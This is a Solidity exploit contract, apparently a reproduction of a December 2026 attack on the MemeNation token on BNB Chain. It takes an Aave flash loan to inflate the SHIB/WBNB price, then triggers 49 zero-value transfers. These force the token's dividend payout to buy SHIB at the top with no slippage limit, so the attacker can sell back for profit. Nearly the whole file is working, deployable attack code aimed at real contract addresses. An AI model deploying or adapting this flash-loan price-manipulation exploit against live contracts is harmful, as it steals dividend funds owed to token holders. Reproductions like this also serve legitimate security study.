// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.27;

// Playground reproduction of the 2026-12-17 MemeNation incident (BNB Chain).
// Same calls as the Foundry suite, with no cheats: an Aave V3 flash loan supplies
// the WBNB working capital, so the contract starts empty and the WBNB left after
// the loan and its premium are repaid is the profit, sent to the attacker EOA.
//
// Every MemeNation transfer that is not from or to an excluded address ends in
// _autoPayout(), which adds up the next five holders' unpaid BNB dividends and
// swaps that BNB for SHIB through PancakeSwap with amountOutMin 0. A 0-token
// transfer is enough to trigger it, so the attacker pumps the SHIB/WBNB price
// with the loan, sends 0 MEMEN 49 times to force MemeNation to buy SHIB at the
// top, then sells the SHIB back into the pool those forced buys lifted.

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
}

interface IPancakeRouter {
    function swapExactTokensForTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external returns (uint256[] memory);
}

interface IAavePool {
    function flashLoanSimple(
        address receiver,
        address asset,
        uint256 amount,
        bytes calldata params,
        uint16 referralCode
    ) external;
}

contract Exploit {
    address constant ATTACKER = 0x1111111111111111111111111111111111111111;
    IERC20 constant WBNB = IERC20(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
    IERC20 constant SHIB = IERC20(0x2859e4544C4bB03966803b044A93563Bd2D0DD4D);
    IERC20 constant MEMEN = IERC20(0xeF9a61e7A7c4D2249c740c4c0458c992598c4714);
    IPancakeRouter constant ROUTER = IPancakeRouter(0x10ED43C718714eb63d5aA57B78B54704E256024E);
    IAavePool constant AAVE = IAavePool(0x6807dc923806fE8Fd134338EABCA509979a7e0cB);
    address constant RECIPIENT = 0xeDdCc31d69efaaeb1d0F7763019b1AAE38Eb441C; // the attack's 0-token transfer target

    uint256 constant LOAN = 0x47cc85152d8692167; // 82.78 WBNB, the attack's loan
    uint256 constant PAYOUT_CALLS = 49; // as in the attack

    function run() external payable {
        // Flash-borrow the WBNB working capital; the whole attack runs in the callback.
        AAVE.flashLoanSimple(address(this), address(WBNB), LOAN, "", 0);
        // After Aave pulled the loan and premium back, the WBNB left over is pure profit.
        uint256 profit = WBNB.balanceOf(address(this));
        WBNB.transfer(ATTACKER, profit);
    }

    function executeOperation(
        address,
        uint256 amount,
        uint256 premium,
        address,
        bytes calldata
    ) external returns (bool) {
        require(msg.sender == address(AAVE), "not Aave");
        WBNB.approve(address(ROUTER), type(uint256).max);
        SHIB.approve(address(ROUTER), type(uint256).max);

        // 1. Buy SHIB with the whole loan: the SHIB/WBNB price goes up.
        swap(address(WBNB), address(SHIB), amount);

        // 2. Each 0-token transfer makes MemeNation buy SHIB with the next five holders'
        //    BNB dividends at the inflated price, with amountOutMin 0.
        for (uint256 i = 0; i < PAYOUT_CALLS; i++) {
            MEMEN.transfer(RECIPIENT, 0);
        }

        // 3. Sell the SHIB back into the pool the forced buys paid into.
        swap(address(SHIB), address(WBNB), SHIB.balanceOf(address(this)));

        // 4. Repay the flash loan plus its premium.
        WBNB.approve(address(AAVE), amount + premium);
        return true;
    }

    function swap(address from, address to, uint256 amount) internal {
        address[] memory path = new address[](2);
        (path[0], path[1]) = (from, to);
        ROUTER.swapExactTokensForTokens(amount, 0, path, address(this), block.timestamp);
    }
}
